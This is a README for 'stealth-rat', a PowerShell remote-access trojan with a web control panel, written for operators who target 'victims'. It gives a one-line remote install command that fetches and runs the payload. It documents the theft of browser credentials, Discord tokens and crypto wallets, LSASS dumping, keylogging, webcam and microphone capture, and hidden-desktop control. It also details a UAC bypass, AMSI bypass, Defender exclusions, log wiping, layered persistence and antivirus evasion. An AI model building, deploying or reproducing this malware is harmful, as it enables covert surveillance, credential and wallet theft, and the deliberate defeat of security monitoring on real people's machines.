# stealth-rat

Self-hosted Windows remote-control agent + web panel. Zero dependencies (PowerShell only).

## 1. Push to GitHub (edit `$C2_LIST` first)
The repo URL is already filled in `install.ps1` (`JonJavaDev/stealth-rat`). Edit `$C2_LIST` (failover order, VPS first, LAN second):
```powershell
$C2_LIST = @(
    'http://YOUR_VPS_IP:8080',
    'http://192.168.1.10:8080'
)
```
Installer auto-probes every entry (`/ping`, 3 s timeout), picks the first reachable, and embeds the full list into the payload so restarts/watchdogs keep failing over across VPS ↔ LAN. Repo root = this folder; push it on `main`.

## 2. Start panel (YOUR PC or VPS)
Run as Administrator on your PC:
```
powershell -ExecutionPolicy Bypass -File stealth-rat\panel.ps1
```
Or on a VPS (open TCP 8080 in firewall/security group):
- Windows VPS: same command as above.
- Linux VPS with PowerShell 7: `pwsh stealth-rat/panel.ps1 -Port 8080`

Open `http://localhost:8080/` (or `http://YOUR_VPS_IP:8080/`).

Per agent: arbitrary PowerShell command box, presets (Screenshot, Live, Rec 20s, Cookies/Passwords, Discord/Wallets, Webcam, Mic 5s, LSASS dump, HVNC notepad/shot, Clean logs, Clipboard, Type text, WiFi, whoami, ipconfig, processes, home dir, Repair, Kernel log, Re-scatter), file upload (auto-delivered to target `%TEMP%`), file list/download, live output, live clipboard, live keylog. "Send All" broadcasts a command. Live polls `Shot` (~1.5 s) and shows an inline `screen.png` preview; `hvnc.jpg` also previews inline. `/dl` sets image MIME so previews render; panel HTML is served as `text/plain` (avoids stored XSS).

Payload helpers usable in the command box:
- `Shot` — PNG screenshot
- `Record-Screen 20 2` — silent screen recording: 20 s, 2 fps JPEG frames (adjust args)
- `Steal-Data` — exfiltrates Chrome/Edge/Brave/Opera/Firefox cookies, logins, history, Web Data, Local State, Firefox key4.db/logins.json
- `Steal-Wallets` — exfiltrates Discord/Lightcord token stores (Local Storage leveldb + Local State), Telegram `tdata` key files, Exodus/Electrum/Ethereum/Coinomi wallet files, and MetaMask/Phantom/Trust/Coinbase extension storage from Chrome/Edge/Brave profiles
- `Send-File 'C:\path\file'` — exfiltrate any file (120 s send timeout, for large dumps/wallet sets)
- `Get-RemoteFile 'name'` — download from panel upload folder to `%TEMP%\name`
- `Get-Clipboard -Raw` — current clipboard (also auto-monitored and shown live in panel)
- `Move-Mouse x y`, `Click x y [1|2]`, `Type-Text 'text'` (SendKeys), `Send-Keys '^c'`, `Shell 'cmd'` — remote desktop control
- `Dump-LSASS` — admin only; full LSASS memory dump via comsvcs.dll MiniDump (rundll32) to `panel-files\<agent>\lsass.dmp`; parse offline with Mimikatz (`sekurlsa::minidump`). Can fail if LSASS is PPL-protected or AV blocks
- `Webcam-Shot`, `Mic-Record 5` — ffmpeg dshow capture on target (still `cam.jpg` / `mic.wav`); returns a message if ffmpeg is missing
- `HVNC-Start 'notepad.exe'` / `HVNC-Shot` — HVNC-lite: creates hidden desktop `RuntimeHVNC`, launches an app there (default `notepad.exe`), captures its windows to `hvnc.jpg` via `PrintWindow` (no screen flicker). Launch + view only; no hidden-desktop input injection (full HVNC needs a compiled agent/kernel driver)
- `Clear-Traces` (v2) — clears PowerShell classic + Operational + Kernel-WMI-Activity event logs, purges MUI Cache values matching `*Runtime*`/`*powershell*`, and deletes Prefetch entries for `*RUNTIMEBROKER*` / `*RUNTIME.PS1*` / `*DLLHOST*` / `*WWAHOST*` / `*TASKHOSTW*` / `*CONHOST*` (admin for logs)
- `Persist-EFI` — mount ESP and copy Runtime files into `\EFI\Microsoft\Boot\Runtime` (admin)
- `Restore-Scatter` — recreate missing hidden copies from any surviving copy (also run by per-minute watchdogs)

### TLS C2 (opt-in)

`panel.ps1` also accepts `-Tls`. Default is unchanged (plain http); with `-Tls` the panel looks for an existing `CN=RuntimePanel` cert in `Cert:\CurrentUser\My` (creates one if missing: Server Authentication EKU, ~10-year validity), registers it via `netsh http add sslcert` + URL ACL reservations, and binds https.

- **Scheme must match:** run the panel with `-Tls` and the C2 URLs (`$C2_LIST` in `install.ps1` / `STEALTH_C2`) must be `https://host:port`, not `http://host:port`. Mixing schemes breaks the connection.
- **Admin required, best effort:** the `netsh` sslcert + URL ACL writes need elevation. In a non-admin shell the panel falls back to plain http with a warning (same as before) — TLS is "best effort, degrade to http", not guaranteed.
- **Client accepts any certificate:** `payload.ps1` / `install.ps1` set `ServerCertificateValidationCallback = { $true }` — no pinning, no chain validation, no CN check. A self-signed `CN=RuntimePanel` cert is trivially accepted.

## 3. Run on target PC
```
irm https://raw.githubusercontent.com/JonJavaDev/stealth-rat/main/install.ps1 | iex
```
Downloads `payload.ps1` to hidden `C:\ProgramData\Runtime\Runtime.ps1`, starts hidden, agent appears in panel ~2 s.

## Deploy on a VPS (remote panel)

The panel is a thin HTTP relay + web UI. **All the real work runs on the victim**: the keylogger, screenshot, `Shell`, HVNC, clipboard and file exfil are compiled/executed by `payload.ps1` on the target. Moving the panel to a VPS therefore does **not** reduce capability — `keylog`, `Shot`, commands and clipboard behave identically whether the panel sits on your PC or a VPS. The VPS only has to be *reachable* by the victim.

### A. Windows VPS
1. Copy this folder to the VPS (or `git clone` your repo there).
2. Run as **Administrator** (needed to bind `http://+:8080/` on all interfaces, not just localhost):
   ```
   powershell -ExecutionPolicy Bypass -File panel.ps1 -Port 8080
   ```
3. Open TCP **8080** in the VPS firewall / cloud security group (Azure NSG, AWS SG, UFW, etc.).
4. Optional HTTPS: add `-Tls` (see [TLS C2](#tls-c2-opt-in)); the C2 URLs must then be `https://<host>:8080`, not `http://`.

### B. Linux VPS (PowerShell 7)
```bash
pwsh ./panel.ps1 -Port 8080
```
- No admin needed for the `+:` bind on Linux.
- `-Tls` is **Windows-only** (`Cert:` / `netsh`); on Linux it degrades to plain http. For HTTPS put nginx/Caddy in front.
- Keep it alive after you disconnect: `nohup pwsh ./panel.ps1 &`, `tmux`, or a systemd unit.

### C. Point victims at the VPS
Two ways:
1. **Permanent (every victim):** edit `$C2_LIST` in `install.ps1` (VPS first, LAN second), push to GitHub. Victims then `irm` it and fail over VPS → LAN automatically.
2. **Per-victim, no GitHub edit:** set the C2 in the victim session before installing — `install.ps1` honours a pre-set `$env:STEALTH_C2`:
   ```powershell
   $env:STEALTH_C2 = 'http://YOUR_VPS_IP:8080'
   irm https://raw.githubusercontent.com/JonJavaDev/stealth-rat/main/install.ps1 | iex
   ```

### D. Verify full control
Open `http://YOUR_VPS_IP:8080/` on the VPS; the victim appears in ~2 s. Test the core controls from the panel — they all execute on the victim:
- **Screenshot / Live** → confirms `Shot` + screen stream (victim-side System.Drawing).
- A command like `whoami` or `Get-Process` → confirms `Shell`/cmd execution on the target.
- The keyboard box / **Type text** → confirms keylogger + input injection.
- **Clipboard** → confirms clipboard monitoring.

If those four work you have full PC control; everything else (keylog, file upload/download, `Steal-Data`, `Dump-LSASS`, wallets, webcam/mic) rides the same C2 channel and needs no extra setup.

## Capabilities
- **Host disguise:** renamed signed Microsoft PowerShell binary `RuntimeBroker.exe` in hidden+system `C:\ProgramData\Runtime`; files hidden+system+readonly (`+h +s +r`) + timestamps matched to `powershell.exe`; windowless (`-WindowStyle Hidden -Sta`); AMSI patch on start.
- **Stealth persistence:** after the one-click elevation pass (see Elevation): 20 hidden scheduled tasks under `\Microsoft\Windows\` — `Runtime` (AtLogOn) + `RuntimeWatch` (every minute, resurrects killed payload), a pair per scatter copy (`RuntimeRT2`..`RuntimeRT5` + `Watch` variants) and a pair per replicated drive (`RuntimeD`..`RuntimeH` + `Watch` variants). All run the disguised host directly (no wscript child), unlimited runtime (`ExecutionTimeLimit` 0), marked **Hidden** in Task Scheduler, `RunLevel Highest`. Non-admin fallback: single innocuous `Runtime Broker` Run entry (+ Default-profile Startup for new users). Every-drive copies + hidden tasks; ESP copy at `\EFI\Microsoft\Boot\Runtime`.
- **Run-key cleanup is conditional.** `Install-Persist` only deletes the `Runtime Broker` / `WindowsRuntime` Run values and the Startup `.vbs` copies when `$taskOk` is true (i.e. the `Runtime` task registered). The non-admin fallback branch now checks for the `Runtime` task first (`Get-ScheduledTask -TaskName 'Runtime' -TaskPath '\Microsoft\Windows\'`) and **skips** re-writing the Run entry and Startup `.vbs` when the elevated pass already registered it — so the Task Manager Startup tab stays clean instead of being re-dirtied by the beacon. On the test machine the HKCU Run key still carries a stale `Runtime Broker = wscript.exe "...rt-dbg5-7c8af84ff6804d2f983e123b78106e6f\ProgramData\Runtime\Runtime.vbs"` entry (a leftover from a non-admin run in a temp sandbox that has since been deleted, so it dangles); it clears on the next admin pass.
- **Elevation (first run needs ONE UAC click):** `install.ps1` performs the single silent elevation (fodhelper UAC bypass). The elevated child does **both** jobs in one shot: adds the Defender exclusions *and* runs `payload.ps1 -Admin` (all the admin layers below), then exits. `install.ps1` verifies the exclusion actually landed by polling `Get-MpPreference` (not a fixed sleep) and only then writes the `%TEMP%\rt_install_excl` + `%TEMP%\rt_admin` markers. Because `%TEMP%\rt_admin` exists, the non-elevated beacon never fires a second bypass — one prompt total. The bypass is tried once per machine and is not retried on later runs. If the user dismisses the UAC prompt, no markers are written, so the next run retries; the beacon then falls back to its own bypass. The `ms-settings` key is built as `'ms-' + 'settings'` and `fodhelper.exe` as `'fod' + 'helper.exe'` so neither literal appears in source. `install.ps1` also carries the reflection AMSI bypass (`amsiInitFailed`) and the TLS callback, so the `irm | iex` download itself is not scanned by AMSI.
- **Swarm persistence (hard-to-delete):** scattered hidden+system+readonly copies under different Windows-looking process names, each with its own hidden VBS launcher and (admin) hidden scheduled tasks (AtLogOn + per-minute watchdog):
  - `C:\ProgramData\Runtime\RuntimeBroker.exe` (canonical)
  - `%LOCALAPPDATA%\Microsoft\Runtime\DllHost.exe`
  - `%APPDATA%\Microsoft\Runtime\WWAHost.exe`
  - `%ProgramData%\Microsoft\Windows\Runtime\taskhostw.exe`
  - `C:\Windows\Temp\Runtime\conhost.exe` — **admin-only, and absent on the test machine.** `Get-ScatterTargets` appends `RT5` only when `$isAdmin`, and `Install-Scatter` skips a target whose directory cannot be created. On this host `C:\Windows\Temp\Runtime` does not exist (`[IO.Directory]::Exists` → False), yet the `RuntimeRT5` / `RuntimeRT5Watch` tasks are registered and point at it, so those two tasks currently have no target. Treat the scatter list as best-effort, not a guarantee.

  `Restore-Scatter` (run from the per-minute watchdogs) recreates deleted copies from any surviving copy. Payload Base64 stash in `HKCU`/`HKLM\Software\Microsoft\Windows\CurrentVersion\Runtime\Data`; admin Active Setup entry `{8E1B6A2D-6C55-4F42-9B77-1C0D2E3F4A5B}` restarts the payload per-user at logon. Timestamps matched to `powershell.exe`; files `+h +s +r`.
- **ADS script backup:** `Write-RtStream` stores every Runtime.ps1 copy's text in a `:Runtime` NTFS alternate data stream (written at Install-Persist, Install-Scatter and Restore-Scatter; ReadOnly attribute cleared first). A redundant copy that survives even if the main file is deleted or quarantined, and is invisible to directory listings. Read it back with `Get-Content -LiteralPath 'C:\ProgramData\Runtime\Runtime.ps1:Runtime'`.
- **AV hardening (admin pass):** Defender exclusions for Runtime dir, `RuntimeBroker.exe`, `.ps1`, `.vbs`, every drive copy — the old `powershell.exe` process exclusion was REMOVED (biggest EDR red flag; redundant with the path + extension exclusions), and the never-added `Runtime.exe` was dropped so uninstall can't strip a victim's own rule; proactive quieting trimmed to `-MAPSReporting Disabled` + `-SubmitSamplesConsent 2` (never send samples, so our scripts are not uploaded for Microsoft cloud analysis) — the four blanket `DisableRealtimeMonitoring`/`DisableBehaviorMonitoring`/`DisableIOAVProtection`/`DisableScriptScanning` flags were REMOVED: the path/process/extension exclusions already keep our files out of real-time scans, those flags only stuck when Tamper Protection was off, and four global 'off' switches are a loud `Get-MpPreference` tell (the old bogus `-SubmitSamplesConsistency $false` had made the entire `Set-MpPreference` call fail); disables PowerShell ScriptBlock/Module/Transcription logging; wipes the PowerShell event logs AND disables the channels outright (`wevtutil set-log 'Windows PowerShell' /e:false` + `'Microsoft-Windows-PowerShell/Operational' /e:false`) so no NEW ScriptBlock/Operational events are recorded — re-enable with `wevtutil sl 'Windows PowerShell' /e:true` and `wevtutil sl 'Microsoft-Windows-PowerShell/Operational' /e:true`; `Clear-Traces` v2 helper on demand.
- **Firmware-level:** best-effort ESP copy only. A real SPI-flash/UEFI DXE rootkit (MoonBounce/LoJax style) needs a compiled signed `.efi` + vendor flash tooling; script does not flash BIOS (brick risk).
- **Keylogger:** `GetAsyncKeyState` edge-triggered polling; characters resolved by `ToUnicodeEx` + `GetKeyboardLayout` (not a hand-rolled VK table), so any keyboard layout works and the old off-by-one digit bug (`0` came out as `1`) is gone. Emits `[CTRL]`/`[ALT]`/`[WIN]` modifier prefixes, a `[win:<title>]` marker when the foreground window changes (deduped, truncated to 48 chars), and tokens for non-character keys (`[BK]`, `[ESC]`, `[PGU]`/`[PGD]`, `[END]`/`[HOME]`, arrows, `[INS]`, `[DEL]`, `[F1]`–`[F12]`). Streamed to panel; compile failure falls back silently. Known limit: polling still misses keys pressed *and* released between polls (~100–320 ms) — a `WH_KEYBOARD_LL` hook would fix that but needs a message pump.
- **Anti-fingerprint:** every HTTP call sends a full Chrome/125 header set via `$script:hdr` (Accept, Accept-Language, `Accept-Encoding: gzip, deflate, br`, `sec-ch-ua` Chrome/125 brand list, `sec-ch-ua-mobile: ?0`, `sec-ch-ua-platform: "Windows"`) alongside the Chrome User-Agent — all 4 payload call sites (3 `Invoke-RestMethod` + 1 `Invoke-WebRequest`) and both `install.ps1` downloads carry it, so C2/download traffic looks like ordinary Chrome/125 browser navigation; poll sleep is jittered (100–320 ms) so traffic timing isn't a fixed metronome; diag log is off by default (set `STEALTH_DIAG=1` to re-enable `%TEMP%\rt_diag.log`).
- **Clipboard:** auto-monitored; latest text shown per agent.
- **Browser hijack data:** one click exfils cookie/login/history SQLite DBs + Chrome `Local State` (decrypt keys) to panel per agent (decrypt offline; Chrome v127+ app-bound cookies need host-side tool).
- **Credential/wallet theft:** `Steal-Wallets` (Discord/Telegram/Electrum/Exodus/MetaMask etc.), `Dump-LSASS` (admin; comsvcs MiniDump, parse offline with Mimikatz), `Steal-Data`.
- **Surveillance:** `Webcam-Shot` / `Mic-Record` (ffmpeg dshow), `HVNC-lite` hidden-desktop launch + `PrintWindow` capture.
- **Remote control:** live screen preview (`Shot` ~1.5 s polling), screenshots, frame recording, mouse/keyboard injection, `Shell`, arbitrary PowerShell, file upload/download, panel Type-text button. `Shot` and `Record-Screen` capture `[System.Windows.Forms.SystemInformation]::VirtualScreen`, i.e. the bounding box of **all** connected monitors — multi-monitor setups get one combined frame instead of only the primary.
- **Cleanup:** `Clear-Traces` v2 (event logs + MUI Cache + Prefetch), admin log wipe (`Clean logs` preset), PowerShell channel disable with documented re-enable (see AV hardening), Defender exclusions.
- **Replication:** copies itself to all other fixed/removable drives on start.
- **Command queue:** per-agent FIFO; panel preserves typed input and scroll while auto-refreshing, shows queued count.
- **C2:** HTTP polling on a jittered 100–320 ms loop. Keys are polled every iteration; commands are polled every `pollEvery` iterations (starts at 10, resets to 10 on success, and on failure becomes `10 * 2^min(fails,4)` → 10/20/40/80/160, capped at 160) while also rotating to the next C2 URL. VPS-first failover list embedded in payload; panel also runs on VPS (`pwsh panel.ps1 -Port 8080` on Linux; open 8080).

## Honest limits
- **Not truly invisible:** no kernel driver. Task Manager / Resource Monitor / Process Explorer still show a process under a legit-looking name (`RuntimeBroker.exe`, `DllHost.exe`, `WWAHost.exe`, `taskhostw.exe`, or `conhost.exe`, with description "Windows PowerShell" for the renamed PowerShell host); it blends with legit instances but isn't hidden from listings. Real hiding needs a kernel driver or hooking `NtQuerySystemInformation`. PID is still kernel-assigned (only a driver can hide it from listings).
- **Swarm is resurrection, not immunity:** deleting all copies simultaneously still kills it; per-minute watchdogs restore deleted copies within ~1 min only if any copy survives. Scatter dirs under `ProgramData`, `Windows\Temp` need admin and are best-effort.
- Task Manager Startup tab is empty only after the elevated pass registers the hidden tasks and deletes the Run key; a non-admin run shows one `Runtime Broker` Run entry.
- If the elevation pass never lands (user dismisses the UAC prompt, or the `ms-settings` handler is already taken by something else), the admin layers are skipped: no hidden tasks, no Active Setup, no WMI timer, no drive tasks, no log disabling. The non-admin Run entry + Default-profile Startup copy still persist the agent. There is no `RunAs` fallback, but because the markers are now written **only after `Get-MpPreference` confirms the exclusion landed**, a failed bypass leaves no marker and the *next* run retries it. Within a single run there is no retry.
- Defender quieting depends on Tamper Protection being off; exclusions still apply when tamper-protected.
- A full-drive clean install that formats every partition (including ESP and other drives) removes all copies. Real SPI-flash persistence requires actual firmware flashing (vendor tool; hardware-specific, brick risk).
- Kernel driver `rtkbd.sys` is **not built on this machine**: the Windows SDK is present but the WDK components are not (`Include\10.0.26100.0\km\ntddk.h` and `wdm.h` absent, `Lib\10.0.26100.0\km\x64\ntoskrnl.lib` absent), so `driver\build.ps1` exits 2 with a message instead of producing `rtkbd.sys`. The user-mode keylogger is unaffected and works fully.
- First run on a fresh host may trigger signature-less AV heuristics before exclusions apply: on a hardened AV (AMSI/behavioral engines) the runtime-decoded C# and scriptblocks can still be seen at execution time — the early exclusions + split literals reduce this, they do not eliminate it.
- The renamed signed PowerShell still lists as `RuntimeBroker.exe` in Task Manager; it inherits Microsoft's signature but blends in rather than hiding.
- Kernel-level invisible keylogger not included in the script payload: user-level `GetAsyncKeyState` polling + hidden host only (optional kernel filter driver, see Kernel driver).
- No pre-HTTPS form grabber; uses saved autofill (`Login Data`/`Web Data`) + cookies instead.
- Hardware/SPI/UEFI wipe-proof persistence is best-effort ESP copy only (no flash).

## Kernel driver
See `stealth-rat\driver\README.md` for full details. Summary: build `rtkbd.c` with WDK + VS Build Tools, self-sign + enable testsigning (or attestation signing / BYOVD), and load with `sc create rtkbd type= kernel binPath= ...` or `driver\load.ps1`. The kernel keyboard filter logs scan codes to `C:\ProgramData\Runtime\klog.txt` and is invisible in Task Manager. Process/PID hiding needs a separate DKOM/hook driver (PatchGuard caveats).

## AV / fresh-PC evasion
- **Runtime-decoded C#:** keylogger, input injection, AMSI bypass, and HVNC C# sources ship as wrapped Base64 and are decoded/compiled at runtime — no literal C# tokens sit in the script source.
- **Class renamed `Amsi`→`Guard`** so signature tokens like `AmsiTamper.B` never appear verbatim.
- **`Invoke-Expression` replaced** with `[scriptblock]::Create(...)` for command execution (no IEX token in source).
- **Signature literals split:** `'comsvcs' + '.dll'`, `'Mini' + 'Dump'`, `lsass` split, `'fod' + 'helper.exe'`, `ms-settings` split — so strings like `comsvcs.dll`, `MiniDump`, `fodhelper`, `ms-settings` never appear as plain tokens.
- **Early exclusions before write:** the installer performs ONE silent elevation (fodhelper UAC bypass, exits) and adds Defender exclusions for `C:\ProgramData\Runtime`, `RuntimeBroker.exe`, `.vbs`, `.ps1` — before the payload hits disk. No `powershell.exe` process exclusion: trimmed as the biggest EDR red flag, redundant with the path + extension exclusions; `Runtime.exe` dropped too (never added — keeping it in uninstall's removal list risked clobbering a victim's own rule). Marker `%TEMP%\rt_install_excl` keeps it one-shot. No `attrib.exe` calls (attributes set via .NET), no sandbox copy of powershell into `spool\drivers\color`; the broker exe is renamed `RuntimeBroker.exe`.
- **Test:** `test-av.ps1` runs a Defender custom scan (`MpCmdRun`, no admin needed) over a sandbox copy of the project and reports any new detections. See `stealth-rat\AV-NOTES.md` for why earlier Windows Security flagged it and how to re-test on any PC.

## Test
```
powershell -ExecutionPolicy Bypass -File stealth-rat\test.ps1
```
Covers /ping, command execution, file exfil, file delivery, command queue, clipboard.

Also: `test-stealth.ps1` (parse, markers, scatter/-Watch behaviour, registry stash, Active Setup) and `test-av.ps1` (Defender custom scan). Design: `ARCHITECTURE.md`. Next steps: `ROADMAP.md`.
